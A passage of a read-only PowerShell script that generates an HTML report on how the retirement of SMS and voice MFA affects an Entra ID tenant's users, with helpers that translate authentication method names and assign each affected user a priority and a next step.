        '<li><strong>A large Moderate count means legacy per-user MFA.</strong> Those users have a phone method registered but do not resolve into modern AMP scope. They are still in scope for the retirement. This assessment cannot read legacy per-user MFA service settings; validate that population manually.</li>'
    }
    $caNote = if ($enforcement.CaKnown) {
        '<li><strong>Policy scope is not effective sign-in behavior.</strong> This run read which Conditional Access policies require MFA, guard security-info registration or rely on a phone-capable strength. It does not simulate whether a given user is challenged at a given sign-in.</li>'
    } else {
        '<li><strong>Policy scope is not effective sign-in behavior.</strong> Conditional Access is not evaluated here. A user in AMP scope may never be challenged, and a user outside it may still be blocked by a grant control this assessment does not read.</li>'
    }
    $assessedExtra = @(
        if ($enforcement.PerUserKnown) { '<li>Legacy per-user MFA state for every user (beta endpoint, read-only).</li>' }
        elseif ($enforcement.PerUserChecked) { '<li>Legacy per-user MFA state, per user (beta endpoint, read-only), with the exceptions listed opposite.</li>' }
        if ($enforcement.CaKnown) { '<li>Conditional Access policies that require MFA, guard security-info registration, or rely on an authentication strength.</li>' }
    ) -join "`n"
    $notAssessedMfa = @(
        if ($enforcement.PerUserChecked -and $enforcement.PerUserUnreadable -gt 0) {
            "<li>Legacy per-user MFA for $($enforcement.PerUserUnreadable) user(s) whose state could not be read. Their PerUserMfaState reads '(unreadable)'; check them in the portal.</li>"
        }
        elseif (-not $enforcement.PerUserKnown) { '<li>Legacy per-user MFA service settings. Reading them requires beta endpoints and broader permissions than this assessment holds.</li>' }
        if ($enforcement.CaKnown) { '<li>Sign-in simulation. Conditional Access policies are read, but whether a given user is challenged at a given sign-in is not evaluated.</li>' }
        else { '<li>Conditional Access. Policy scope is not the same as being challenged at sign-in.</li>' }
        '<li>Security defaults. When on, they also require MFA; this assessment does not read them.</li>'
    ) -join "`n"

    $html = @"
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<!-- No scripts, no external requests. Defense in depth behind the HTML encoding:
     even if an encoding bug slipped through, nothing can execute or phone home. -->
<meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'; img-src data:; form-action 'none'; base-uri 'none'">
<meta name="referrer" content="no-referrer">
<title>$(ConvertTo-SafeHtml $title)</title>
<style>
/* Light document, brand accents. This file gets emailed, archived, and printed to PDF;
   a dark background costs a reader half a toner cartridge and reads as a dashboard
   screenshot rather than a deliverable. */
:root {
  --navy: #0E1B2C; --navy-2: #16273D; --accent: #0F9D6E;
  --ink: #14202E; --ink-2: #4A5C70; --ink-3: #6E8095;
  --rule: #DDE4EC; --panel: #F5F8FB; --page: #FFFFFF;
  --crit: #C22B2B; --high: #C25E17; --mod: #A8820A; --low: #0F9D6E;
}
* { box-sizing: border-box; }
html { -webkit-print-color-adjust: exact; print-color-adjust: exact; }
body { margin: 0; background: var(--page); color: var(--ink);
  font: 15px/1.6 -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }

.masthead { background: var(--navy); color: #fff; padding: 30px 0 26px;
  border-bottom: 4px solid var(--accent); }
.wrap { max-width: 1140px; margin: 0 auto; padding: 0 28px; }
.eyebrow { font-size: 11px; letter-spacing: 2.2px; text-transform: uppercase;
  color: var(--accent); font-weight: 700; margin-bottom: 8px; }
h1 { font-size: 30px; margin: 0 0 6px; letter-spacing: -0.4px; font-weight: 650; }
.masthead .sub { color: #A9BDD2; font-size: 13.5px; }
.tag { display: inline-block; border: 1px solid var(--accent); color: var(--accent);
  border-radius: 3px; padding: 2px 9px; font-size: 10.5px; letter-spacing: 1.4px;
  font-weight: 700; vertical-align: 4px; margin-left: 10px; }

main { padding: 8px 0 60px; }
h2 { font-size: 12.5px; text-transform: uppercase; letter-spacing: 1.6px;
  color: var(--ink-3); margin: 42px 0 14px; font-weight: 700;
  padding-bottom: 8px; border-bottom: 1px solid var(--rule); }

.lede p { margin: 0 0 12px; font-size: 16px; line-height: 1.65; max-width: 74ch; }
.lede p:first-child { font-size: 17.5px; color: var(--ink); font-weight: 500; }

.clock { display: flex; gap: 14px; flex-wrap: wrap; margin: 18px 0 4px; }
/* Direct children only. A bare `.clock div` also matches the nested .d and .t blocks
   and paints a card border around each line inside the card. */
.clock > div { background: var(--panel); border: 1px solid var(--rule);
  border-left: 3px solid var(--accent); border-radius: 4px; padding: 13px 17px; flex: 1 1 240px; }
.clock .d { font-size: 21px; font-weight: 700; letter-spacing: -0.3px; }
.clock .t { font-size: 12px; color: var(--ink-2); margin-top: 3px; line-height: 1.45; }

/* The one number a reader should leave with. Given its own band above the risk cards
   because it answers a different question: not "how much work", but "who stops working". */
.headline { display: flex; align-items: center; gap: 22px; border: 1px solid var(--rule);
  border-left: 4px solid var(--crit); border-radius: 6px; padding: 20px 24px;
  background: var(--panel); }
.headline.good { border-left-color: var(--low); }
.headline .hn { font-size: 46px; font-weight: 700; line-height: 1; letter-spacing: -1.5px;
  color: var(--crit); font-variant-numeric: tabular-nums; }
.headline.good .hn { color: var(--low); }
.headline .ht { font-size: 13.5px; line-height: 1.55; color: var(--ink); max-width: 74ch; }

.bar { display: flex; height: 12px; border-radius: 3px; overflow: hidden;
  background: var(--panel); border: 1px solid var(--rule); margin: 4px 0 10px; }
.seg { height: 100%; }
.s-crit { background: var(--crit); } .s-high { background: var(--high); }
.s-mod { background: var(--mod); }  .s-low { background: var(--low); }
.legend { display: flex; gap: 18px; flex-wrap: wrap; font-size: 12px; color: var(--ink-2); }
.legend span { display: inline-flex; align-items: center; gap: 6px; }
.dot { width: 9px; height: 9px; border-radius: 2px; display: inline-block; }

.grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(140px, 1fr));
  gap: 12px; margin-top: 16px; }
.card { background: var(--panel); border: 1px solid var(--rule); border-radius: 5px;
  padding: 15px 17px; }
.card .n { font-size: 27px; font-weight: 700; line-height: 1.1; letter-spacing: -0.5px; }
.card .l { font-size: 10.5px; text-transform: uppercase; letter-spacing: 1.1px;
  color: var(--ink-3); margin-top: 6px; font-weight: 600; }
.card.crit .n { color: var(--crit); } .card.high .n { color: var(--high); }
.card.mod .n { color: var(--mod); }   .card.low .n { color: var(--low); }

dl { display: grid; grid-template-columns: 240px 1fr; gap: 0; margin: 0;
  border: 1px solid var(--rule); border-radius: 5px; overflow: hidden; }
dt { color: var(--ink-2); font-size: 12.5px; font-weight: 600;
  padding: 10px 16px; background: var(--panel); border-bottom: 1px solid var(--rule); }
dd { margin: 0; font-size: 13px; padding: 10px 16px; word-break: break-word;
  border-bottom: 1px solid var(--rule); }
dl > dt:last-of-type, dl > dd:last-of-type { border-bottom: 0; }

.band { margin-top: 30px; }
.band-h { font-size: 15px; margin: 0 0 4px; font-weight: 700; letter-spacing: 0.2px;
  padding-left: 11px; border-left: 4px solid var(--rule); }
.band-h.crit { border-left-color: var(--crit); color: var(--crit); }
.band-h.high { border-left-color: var(--high); color: var(--high); }
.band-h.mod  { border-left-color: var(--mod);  color: var(--mod); }
.band-n { background: var(--panel); border: 1px solid var(--rule); color: var(--ink-2);
  font-size: 11.5px; border-radius: 10px; padding: 1px 9px; margin-left: 6px;
  vertical-align: 2px; font-weight: 700; }
.band-blurb { font-size: 12.5px; color: var(--ink-2); margin: 6px 0 12px;
  padding-left: 15px; max-width: 88ch; }

.tablewrap { overflow-x: auto; }
/* Fixed layout so every band's table lines up with the others. With auto layout each
   table sizes to its own content and the columns visibly jump between bands. */
table { width: 100%; border-collapse: collapse; font-size: 13px; table-layout: fixed; }
col.c-user { width: 20%; } col.c-type { width: 6%; } col.c-scope { width: 10%; }
col.c-phone { width: 13%; } col.c-pwless { width: 12%; } col.c-why { width: 39%; }
/* Header labels are single words wider than their columns under fixed layout, which
   makes them overrun the next header instead of wrapping. */
th { text-align: left; font-size: 10.5px; text-transform: uppercase; letter-spacing: 0.9px;
  color: var(--ink-3); border-bottom: 2px solid var(--rule); padding: 9px 10px; font-weight: 700;
  background: var(--panel); overflow-wrap: anywhere; }
td { border-bottom: 1px solid var(--rule); padding: 11px 10px; vertical-align: top; }
tbody tr:nth-child(even) td { background: #FAFCFE; }
.name { font-weight: 600; }
/* Guest UPNs carry the #EXT# suffix and run long; fixed layout needs an explicit
   instruction to break them rather than push the column open. */
.name, .upn, .mono { overflow-wrap: anywhere; }
.upn { font-weight: 400; color: var(--ink-3); font-size: 11.5px; margin-top: 2px; }
.mono { font-family: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace; font-size: 11.5px; }
.reason { color: var(--ink-2); font-size: 12px; }
/* The next step is the operative half of this column, so it is set apart from the
   diagnosis above it rather than running on as one paragraph. */
.next { margin-top: 8px; padding-top: 8px; border-top: 1px dashed var(--rule);
  color: var(--ink); font-size: 12px; line-height: 1.5; }
.next-l { display: block; font-size: 9.5px; letter-spacing: 1px; text-transform: uppercase;
  color: var(--accent); font-weight: 700; margin-bottom: 3px; }
.yes { color: var(--low); font-weight: 700; } .no { color: var(--crit); font-weight: 700; }
.admin { background: var(--crit); color: #fff; font-size: 9px; font-weight: 700;
  padding: 2px 5px; border-radius: 2px; letter-spacing: 0.8px; margin-left: 7px;
  vertical-align: 1px; }
.empty { background: var(--panel); border: 1px solid var(--rule); border-radius: 5px;
  padding: 26px; color: var(--ink-2); font-size: 13.5px; line-height: 1.6; }

.note { background: var(--panel); border: 1px solid var(--rule);
  border-left: 3px solid var(--mod); border-radius: 4px; padding: 16px 22px;
  font-size: 13px; color: var(--ink-2); }
.note ul { margin: 0; padding-left: 18px; } .note li { margin-bottom: 9px; }
.note li:last-child { margin-bottom: 0; }
.note strong { color: var(--ink); }

.method { display: grid; grid-template-columns: 1fr 1fr; gap: 22px; font-size: 12.5px;
  color: var(--ink-2); }
.method h4 { font-size: 12px; text-transform: uppercase; letter-spacing: 1px;
  color: var(--ink); margin: 0 0 8px; }
.method ul { margin: 0; padding-left: 17px; } .method li { margin-bottom: 6px; }

footer { margin-top: 46px; padding-top: 18px; border-top: 1px solid var(--rule);
  color: var(--ink-3); font-size: 11.5px; line-height: 1.6; }

@media (max-width: 720px) {
  dl { grid-template-columns: 1fr; }
  dt { border-bottom: 0; padding-bottom: 2px; }
  .method { grid-template-columns: 1fr; }
}

@media print {
  @page { margin: 14mm; }
  body { font-size: 10.5pt; }
  .wrap { max-width: none; padding: 0; }
  .masthead { padding: 0 0 12px; background: #fff; color: var(--ink);
    border-bottom: 3px solid var(--navy); }
  .masthead .sub { color: var(--ink-2); }
  .eyebrow { color: var(--navy); }
  .tag { border-color: var(--ink-3); color: var(--ink-3); }
  h2 { margin-top: 22px; page-break-after: avoid; }
  .band, .card, .clock div, .note, .empty { page-break-inside: avoid; }
  .band-h { page-break-after: avoid; }
  /* Repeat column headers when a band's table spans pages, or page two is unreadable. */
  thead { display: table-header-group; }
  tr { page-break-inside: avoid; }
  a { text-decoration: none; color: inherit; }
}
</style>
</head>
<body>

<header class="masthead">
<div class="wrap">
<div class="eyebrow">Entra ID &middot; SMS and voice retirement</div>
<h1>$(ConvertTo-SafeHtml $heading)<span class="tag">READ-ONLY</span></h1>
<div class="sub">
Migration impact assessment &middot;
Tenant $(ConvertTo-SafeHtml $Summary.TenantId) &middot;
$(ConvertTo-SafeHtml $now.ToString('d MMMM yyyy, HH:mm')) local &middot;
$(ConvertTo-SafeHtml $Summary.EnabledUsersAssessed) enabled users evaluated &middot;
No tenant settings were changed
</div>
</div>
</header>

<main class="wrap">

<h2>Summary</h2>
<div class="lede">
$summaryHtml
</div>

<div class="clock">
<div><div class="d">$autoEnableCount</div><div class="t"><strong>1 September 2026</strong> &mdash; $autoEnableText</div></div>
<div><div class="d">$retirementCount</div><div class="t"><strong>1 February 2027</strong> &mdash; $($wording.RetirementTile)</div></div>
<div><div class="d">$laterRetirementCount</div><div class="t"><strong>1 July 2027</strong> &mdash; $($wording.LaterTile)</div></div>
</div>

<h2>$($wording.StoppedHeading)</h2>
<div class="headline $(if ($blockedAtRetirement -gt 0) { 'bad' } else { 'good' })">
<div class="hn">$blockedAtRetirement</div>
<div class="ht">
$(if ($blockedAtRetirement -gt 0) {
"user$(if ($blockedAtRetirement -ne 1) { 's' }) hold a phone number as their only method that satisfies MFA. $($wording.HeadlineStopped)"
} else {
$wording.HeadlineNobody
})
</div>
</div>
$splitHtml
$externalHtml

<h2>Exposure</h2>
<div class="bar">$barSegments</div>
<div class="legend">
<span><i class="dot s-crit"></i>Critical $critical</span>
<span><i class="dot s-high"></i>High $high</span>
<span><i class="dot s-mod"></i>Moderate $moderate</span>
<span><i class="dot s-low"></i>Low $low</span>
</div>

<div class="grid">
<div class="card crit"><div class="n">$critical</div><div class="l">Critical</div></div>
<div class="card high"><div class="n">$high</div><div class="l">High</div></div>
<div class="card mod"><div class="n">$moderate</div><div class="l">Moderate</div></div>
<div class="card low"><div class="n">$low</div><div class="l">Low</div></div>
<div class="card"><div class="n">$candidates</div><div class="l">Migration candidates</div></div>
<div class="card"><div class="n">$(ConvertTo-SafeHtml $Summary.PasswordlessCapableInScope)</div><div class="l">Already passwordless</div></div>
<div class="card"><div class="n">$(ConvertTo-SafeHtml (Get-PropertyValue $Summary 'UsersWithPasskey'))</div><div class="l">Hold a passkey</div></div>
<div class="card"><div class="n">$(ConvertTo-SafeHtml (& $notAvailableIfNull (Get-PropertyValue $Summary 'UsersWithoutPasskey')))</div><div class="l">No passkey</div></div>
<div class="card"><div class="n">$(ConvertTo-SafeHtml (& $notAvailableIfNull (Get-PropertyValue $Summary 'UsersMissingFromReport')))</div><div class="l">Unknown status</div></div>
<div class="card"><div class="n">$(ConvertTo-SafeHtml (& $notAvailableIfNull (Get-PropertyValue $Summary 'UsersWithSurvivingMfa')))</div><div class="l">MFA beyond SMS/voice</div></div>
<div class="card"><div class="n">$(ConvertTo-SafeHtml (& $notAvailableIfNull (Get-PropertyValue $Summary 'UsersWithoutSurvivingMfa')))</div><div class="l">No MFA beyond SMS/voice</div></div>
<div class="card"><div class="n">$(ConvertTo-SafeHtml (& $notAvailableIfNull (Get-PropertyValue $Summary 'CampaignCandidates')))</div><div class="l">SMS/voice, no passkey</div></div>
</div>
<p class="note">These are registration figures, not usage or policy-eligibility figures. A registered passkey is not evidence that it has been used or that the user is inside the passkey policy's scope, and &quot;no passkey&quot; is not the same as being locked out on 2027-02-01 &mdash; see the per-user rows for what else each user holds. &quot;SMS/voice, no passkey&quot; is a subset of &quot;No passkey&quot;, not the whole of it.$(
    $discoveryComplete = Get-PropertyValue $Summary 'PrivilegeDiscoveryComplete'
    $omitted = Get-PropertyValue $Summary 'NoPasskeyPrivilegedOmitted'
    if ($null -eq $discoveryComplete) {
        ' This report predates privileged-account exclusion, so the figures above include privileged users and no targeting list was produced for it.'
    }
    elseif (-not $discoveryComplete) {
        ' <strong>Privileged-account discovery did not complete on this run, so no targeting list was produced.</strong> ' + (ConvertTo-SafeHtml ([string](Get-PropertyValue $Summary 'PrivilegeDiscoveryGaps')))
    }
    else {
        " The tenant-wide figures above include privileged accounts. The targeting exports exclude them: $(ConvertTo-SafeHtml ([string]$omitted)) held back from the no-passkey list and $(ConvertTo-SafeHtml ([string](Get-PropertyValue $Summary 'CampaignPrivilegedOmitted')))" + ' from the SMS/voice campaign list, to be worked by hand rather than in a bulk campaign. Omitted does not mean lower risk.' + $(
            # Absent from a summary older than the external hold-back, when external users
            # were still on the lists: say nothing rather than claim none were held out.
            $externalOmitted = Get-PropertyValue $Summary 'NoPasskeyExternalOmitted'
            if ($null -ne $externalOmitted -and [int]$externalOmitted -gt 0) {
                " External users are held out as well, because they cannot register a passkey in this tenant: $(ConvertTo-SafeHtml ([string]$externalOmitted)) from the no-passkey list and $(ConvertTo-SafeHtml ([string](Get-PropertyValue $Summary 'CampaignExternalOmitted'))) from the SMS/voice campaign list."
            })
    })</p>

<h2>Tenant configuration</h2>
<dl>
<dt>Registration campaign</dt><dd>$(ConvertTo-SafeHtml $Summary.RegistrationCampaignState)</dd>
<dt>Policy migration</dt><dd>$(ConvertTo-SafeHtml $Summary.PolicyMigrationState)$(if ($Summary.PolicyMigrationState -ne 'migrationComplete') { ' &mdash; the legacy per-user MFA and SSPR portal pages still apply and must be reviewed by hand' })</dd>
<dt>CA policies requiring MFA</dt><dd>$(ConvertTo-SafeHtml $(if ($Summary.CaPoliciesRequiringMfa) { $Summary.CaPoliciesRequiringMfa } else { 'none found' }))</dd>
$(
    # Through Get-PropertyValue: a summary from an older build has neither field, and that
    # is "not assessed by that build", not "none found".
    $registration = Get-PropertyValue $Summary 'CaPoliciesOnRegistration'
    $phoneNotPasskey = Get-PropertyValue $Summary 'AuthStrengthsPhoneNotPasskey'
    $registrationText = if ($null -eq $registration) { 'not assessed by the build that wrote this report' }
        elseif ($registration) { $registration } else { 'none found' }
    $phoneNotPasskeyText = if ($null -eq $phoneNotPasskey) { 'not assessed by the build that wrote this report' }
        elseif ($phoneNotPasskey) { $phoneNotPasskey } else { 'none found' }
    # The explanation rides only on a real list: after 'none found' or '(unreadable)' it
    # would read as a claim about policies that were not seen.
    $listed = { param($value) $value -and $value -ne '(unreadable)' }
    "<dt>CA policies on security-info registration</dt><dd>$(ConvertTo-SafeHtml $registrationText)$(if (& $listed $registration) { ' &mdash; a policy that blocks this page also suppresses the passkey registration nudge for the users it covers' })</dd>`n" +
    "<dt>Strengths accepting SMS/voice but not a passkey</dt><dd>$(ConvertTo-SafeHtml $phoneNotPasskeyText)$(if (& $listed $phoneNotPasskey) { ' &mdash; registering a passkey does not satisfy these' })</dd>"
)
<dt>SMS method state</dt><dd>$(ConvertTo-SafeHtml $Summary.SmsPolicyState)</dd>
<dt>SMS include targets</dt><dd>$(ConvertTo-SafeHtml $(if ($Summary.SmsPolicyInclude) { $Summary.SmsPolicyInclude } else { 'none' }))</dd>
<dt>SMS exclude targets</dt><dd>$(ConvertTo-SafeHtml $(if ($Summary.SmsPolicyExclude) { $Summary.SmsPolicyExclude } else { 'none' }))</dd>
<dt>Voice method state</dt><dd>$(ConvertTo-SafeHtml $Summary.VoicePolicyState)</dd>
<dt>Voice include targets</dt><dd>$(ConvertTo-SafeHtml $(if ($Summary.VoicePolicyInclude) { $Summary.VoicePolicyInclude } else { 'none' }))</dd>
<dt>Voice exclude targets</dt><dd>$(ConvertTo-SafeHtml $(if ($Summary.VoicePolicyExclude) { $Summary.VoicePolicyExclude } else { 'none' }))</dd>
<dt>Users in SMS scope</dt><dd>$(ConvertTo-SafeHtml $Summary.InSmsPolicyScope)</dd>
<dt>Users in voice scope</dt><dd>$(ConvertTo-SafeHtml $Summary.InVoicePolicyScope)</dd>
<dt>Oldest report row</dt><dd>$(ConvertTo-SafeHtml $Summary.OldestReportRowUtc) &mdash; the registration report lags live directory state, so this is the age of the evidence</dd>
<dt>Users missing from report</dt><dd>$(ConvertTo-SafeHtml $Summary.UsersMissingFromReport)</dd>
<dt>Still default to SMS/voice at sign-in</dt><dd>$(ConvertTo-SafeHtml $Summary.UsersDefaultingToPhonePrompt) &mdash; $($wording.DefaultPromptNote)</dd>
</dl>

<h2>Actionable findings ($($actionable.Count))</h2>
<div class="tablewrap">
$findingsHtml
</div>

<h2>Read this before acting</h2>
<div class="note">
<ul>
<li><strong>Critical rows are individual work.</strong> Privileged accounts that cannot satisfy MFA after retirement. Register a FIDO2 key or platform passkey and verify with a real test sign-in. Check emergency-access accounts specifically; they are the ones most likely to have a phone number attached that nobody has looked at in a year.</li>
<li><strong>Register the new method before removing the phone method.</strong> Doing it in the other order creates the lockout you are working to prevent.</li>
$moderateNote
$caNote
<li><strong>Guests follow a separate Microsoft timeline</strong> for passkey support. Validate B2B readiness independently before assuming a guest can register on the same schedule as a member.</li>
</ul>
</div>

<h2>Scope and method</h2>
<div class="method">
<div>
<h4>What was assessed</h4>
<ul>
<li>Every enabled user object returned by Graph, members and guests, with full pagination.</li>
<li>SMS and voice authentication methods policy include and exclude targets, resolved to users through nested group membership.</li>
<li>The authentication methods registration report, per user.</li>
<li>Registration campaign state, which Microsoft sets to Microsoft managed for in-scope tenants on 1 September 2026.</li>
$assessedExtra
</ul>
</div>
<div>
<h4>What was not</h4>
<ul>
<li>Disabled users. The registration report does not return them.</li>
$notAssessedMfa
<li>Non-human accounts. Shared mailboxes and service accounts appear as ordinary users and should be reviewed before they become tickets.</li>
</ul>
</div>
</div>

<footer>
Generated by Get-EntraSmsVoiceMigrationImpact.ps1. Read-only assessment; every Microsoft Graph call was a GET and no tenant setting was modified.<br>
This report contains identity-security metadata including administrative status and registered authentication methods. Handle and retain it with the same controls you apply to a penetration test report.<br>
Timeline dates are per Microsoft Learn: passkeys by default and retirement of Microsoft-provided SMS and voice authentication. Customer-managed telecom providers can be configured from $($providerDate.ToString('d MMMM yyyy')).
</footer>

</main>
</body>
</html>
"@

    Write-ProtectedFile -TargetPath $Path -SkipAclHardening:$SkipAclHardening -Writer {
        param([string]$Destination)
        $html | Out-File -LiteralPath $Destination -Encoding utf8 -Force
    }
    return $Path
}

function Get-FriendlyMethodName {
    # Turns 'mobilePhone; microsoftAuthenticatorPush; softwareOneTimePasscode' into
    # 'Phone + Authenticator + App code'. The enum spellings are for Graph; the action
    # list is for a person, and every extra decode a technician performs per row is time
    # taken from the actual work. Unknown names pass through untranslated -- hiding a
    # method a person holds is worse than an awkward word in a cell.
    param([string]$Methods)

    if ($Methods -eq $script:NoReportRowMarker) { return 'Unknown - not in the registration report' }
    if ([string]::IsNullOrWhiteSpace($Methods)) { return 'Nothing registered' }

    # Raw enum name -> display name, both generations of spellings. Ordered strongest
    # first so the cell reads best-method-leading.
    $map = [ordered]@{
        'passKeyDeviceBound'              = 'Passkey'
        'passKeyDeviceBoundAuthenticator' = 'Passkey'
        'passKeyDeviceBoundWindowsHello'  = 'Passkey'
        'passKeySynced'                   = 'Passkey'
        'fido2SecurityKey'                = 'FIDO2 key'
        'fido'                            = 'FIDO2 key'
        'windowsHelloForBusiness'         = 'Windows Hello'
        'macOsSecureEnclaveKey'           = 'Platform key (macOS)'
        'x509Certificate'                 = 'Certificate'
        'x509CertificateSingleFactor'     = 'Certificate'
        'x509CertificateMultiFactor'      = 'Certificate'
        'microsoftAuthenticatorPasswordless' = 'Authenticator (passwordless)'
        'microsoftAuthenticatorPush'      = 'Authenticator'
        'appNotification'                 = 'Authenticator'
        'softwareOneTimePasscode'         = 'App code'
        'appCode'                         = 'App code'
        'hardwareOneTimePasscode'         = 'Hardware token'
        'mobilePhone'                     = 'Phone'
        'sms'                             = 'Phone'
        'mobileSMS'                       = 'Phone'
        'alternateMobilePhone'            = 'Alt phone'
        'alternateMobileCall'             = 'Alt phone'
        'officePhone'                     = 'Office phone'
        'mobileCall'                      = 'Phone'
        'smsSignIn'                       = 'SMS sign-in'
        'temporaryAccessPass'             = 'TAP'
        'temporaryAccessPassMultiUse'     = 'TAP'
        'externalAuthMethod'              = 'External MFA provider'
        'qrCode'                          = 'QR code + PIN'
        'email'                           = 'Email'
        'securityQuestion'                = 'Security questions'
        'appPassword'                     = 'App password'

        # userDefaultAuthenticationMethod, not usageAuthMethod: the enum
        # systemPreferredAuthenticationMethods and userPreferredMethodForSecondaryAuthentication
        # use for the PreferredMethod column. Spelled differently from the methodsRegistered
        # enum above -- a preferred voice call is 'voiceMobile', not 'mobileCall'.
        'push'                            = 'Authenticator'
        'oath'                            = 'App code'
        'voiceMobile'                     = 'Phone'
        'voiceAlternateMobile'            = 'Alt phone'
        'voiceOffice'                     = 'Office phone'
        'none'                            = 'None set'
        # The older StrongAuthenticationMethod spellings for the same values. A live tenant
        # returned these rather than the documented ones, so without them the column shows
        # a reader raw enum names like 'PhoneAppNotification' where every other cell in the
        # file is in words. Case-insensitive lookup already covers WindowsHelloForBusiness
        # and the x509 names above; these have no lowercase twin to fall back on.
        'PhoneAppNotification'            = 'Authenticator'
        'PhoneAppOTP'                     = 'App code'
        'OneWaySMS'                       = 'Phone'
        'TwoWayVoiceMobile'               = 'Phone'
        'TwoWayVoiceAlternateMobile'      = 'Alt phone'
        'TwoWayVoiceOffice'               = 'Office phone'
        'Fido2'                           = 'FIDO2 key'
    }

    $raw = @($Methods -split ';' | ForEach-Object { $_.Trim() } | Where-Object { $_ })
    $friendly = [System.Collections.Generic.List[string]]::new()
    foreach ($key in $map.Keys) {
        if (($raw -contains $key) -and (-not $friendly.Contains($map[$key]))) {
            $friendly.Add($map[$key])
        }
    }
    foreach ($name in $raw) {
        # -not $friendly.Contains: the mapped names above are de-duplicated as they are
        # added, and an unrecognised one has to be too, or a user holding the same unknown
        # method twice reads as 'xx + xx'.
        if ((-not $map.Contains($name)) -and (-not $friendly.Contains($name))) { $friendly.Add($name) }
    }
    return ($friendly -join ' + ')
}

function Get-FriendlySignInAge {
    param([string]$Age)

    if ($Age -eq $script:SignInAgeNever) { return 'Never recorded' }
    if ($Age -eq $script:SignInAgeUnavailable) { return 'Unknown' }
    $days = 0
    if ([int]::TryParse($Age, [ref]$days)) {
        if ($days -eq 0) { return 'Today' }
        if ($days -eq 1) { return 'Yesterday' }
        return "$days days ago"
    }
    return $Age
}

function Get-ActionListEntry {
    # One verdict per actionable row: which queue it belongs to, what is actually wrong,
    # and what to do -- each short enough to read in a spreadsheet cell. The full-sentence
    # reasoning stays in the assessment CSV's Reason and NextStep columns; this file is
    # the one a technician works top-down, and it earns its keep by being scannable.
    param([Parameter(Mandatory)]$Row)

    $blocked = Test-RowFlag (Get-PropertyValue $Row 'BlockedAtRetirement')
    $admin = Test-RowFlag (Get-PropertyValue $Row 'IsAdmin')
    $age = [string](Get-PropertyValue $Row 'DaysSinceLastSignIn')
    $ageKey = Get-SignInAgeSortKey $age
    $stale = ($age -eq $script:SignInAgeNever) -or
        (($ageKey -ge $script:StaleSignInDays) -and ($ageKey -ne [int]::MaxValue))
    $legacyState = [string](Get-PropertyValue $Row 'PerUserMfaState')
    $legacy = $legacyState -in @('enabled', 'enforced')
    $isGuest = ([string](Get-PropertyValue $Row 'UserType')) -eq 'Guest'
    $inScope = (Test-RowFlag (Get-PropertyValue $Row 'InSmsPolicyScope')) -or
        (Test-RowFlag (Get-PropertyValue $Row 'InVoicePolicyScope'))
    $hasPhone = -not [string]::IsNullOrWhiteSpace([string](Get-PropertyValue $Row 'PhoneMethodsRegistered'))
    # The separate external group: a phone is their only method too, so they rank with the
    # stopped users, but the instruction cannot be "register a passkey". A row from an
    # export that predates the column reads as internal.
    $external = Test-RowFlag (Get-PropertyValue $Row 'ExternalUser')
    $deadline = [string](Get-PropertyValue $Row 'RetirementDate')
    if (-not $deadline) { $deadline = '2027-02-01' }

    # Lockouts outrank everything, including staleness: a dormant account that would stop
    # working is still worked first, with the leaver check folded into its instruction.
    # An active person outranks a probable leaver, which is why 4 exists at all.
    $rank = if ($blocked) { 1 } elseif ($admin) { 2 } elseif ($stale) { 4 } else { 3 }
    $priority = @{ 1 = '1 - Lockout'; 2 = '2 - Admin'; 3 = '3 - Migrate'; 4 = '4 - Likely leaver' }[$rank]

    $problem = if ($blocked -and $external) {
        "External user: a phone is their only MFA here, it stops working after $deadline, and a passkey cannot be registered in this tenant yet"
    }
    elseif ($blocked) {
        "A phone is the only MFA that still works after $deadline" + $(if ($admin) { ' - and this is an admin' } else { '' })
    }
    # External users who are not phone-only: the passkey fixes below (a FIDO2 key for an
    # admin, the registration campaign for the rest) are ones they cannot follow in this
    # tenant, and the campaign lists already leave them out.
    elseif ($external) {
        $what = if ($admin) { 'admin without a phishing-resistant method' }
            elseif ($legacy) { "user on legacy per-user MFA ($legacyState)" }
            elseif ($inScope) { 'user in SMS/voice policy scope' }
            else { 'user with a phone registered outside every policy scope' }
        "External ${what}; a passkey cannot be registered for them in this tenant yet"
    }
    elseif ($admin) {
        'Admin without a phishing-resistant method' + $(if ($legacy) { " (legacy MFA $legacyState)" } else { '' })
    }
    elseif ($legacy) { "On legacy per-user MFA ($legacyState); the passkey campaign cannot reach them" }
    elseif ($isGuest -and $inScope) { 'Guest in SMS/voice policy scope with no surviving method' }
    elseif ($inScope) { 'In SMS/voice policy scope with no surviving method' }
    else { 'Phone registered outside every policy scope - likely a stale registration' }

    $doThis = if ($rank -eq 4) {
        if ($isGuest) { 'Confirm this guest still needs access; remove the guest instead of migrating them.' }
        else { 'Check the leaver process first. If they are gone, disable and deprovision instead of migrating.' }
    }
    elseif ($blocked -and $external) {
        $step = 'Have them register Microsoft Authenticator or another surviving method in this tenant, or trust MFA from their home tenant in cross-tenant access settings if it uses Microsoft Entra. Remove the phone once that works.'
        if ($stale) { $step = "Dormant - confirm this external user still needs access first. Then: $step" }
        $step
    }
    elseif ($external) {
        $step = 'A passkey cannot be registered for external users in this tenant yet, so keep them out of the passkey campaign. Confirm they hold Microsoft Authenticator or another surviving method here, or trust MFA from their home tenant in cross-tenant access settings if it uses Microsoft Entra.'
        if ($legacy) { $step = "Convert off legacy per-user MFA ($legacyState) first. $step" }
        if ($admin) { $step += " Confirm with the role's owner that this external account still needs it." }
        if ($hasPhone) { $step += ' Remove the phone once that works.' }
        if ($stale) { $step = "Dormant - confirm this external user still needs access first. Then: $step" }
        $step
    }
    elseif ($blocked) {
        $step = 'Issue a Temporary Access Pass, have them register a passkey or Authenticator, verify it works, then remove the phone.'
        if ($legacy) { $step += ' Convert off legacy per-user MFA in the same session.' }
        if ($stale) { $step = "Dormant - confirm with the leaver process first. Then: $step" }
        $step
    }
    elseif ($admin) {
        $step = 'Book a session: register a FIDO2 key or passkey and test a real sign-in.'
        if ($legacy) { $step += ' Convert off legacy per-user MFA once it works.' }
        if ($hasPhone) { $step += ' Remove the phone last.' }
        if ($stale) { $step = "Dormant - confirm with the leaver process first. Then: $step" }
        $step
    }
    elseif ($isGuest) {
        'Confirm this guest can register a passkey (B2B support is on its own timeline) before setting a date. Leave the phone until a replacement works.'
    }
    else {
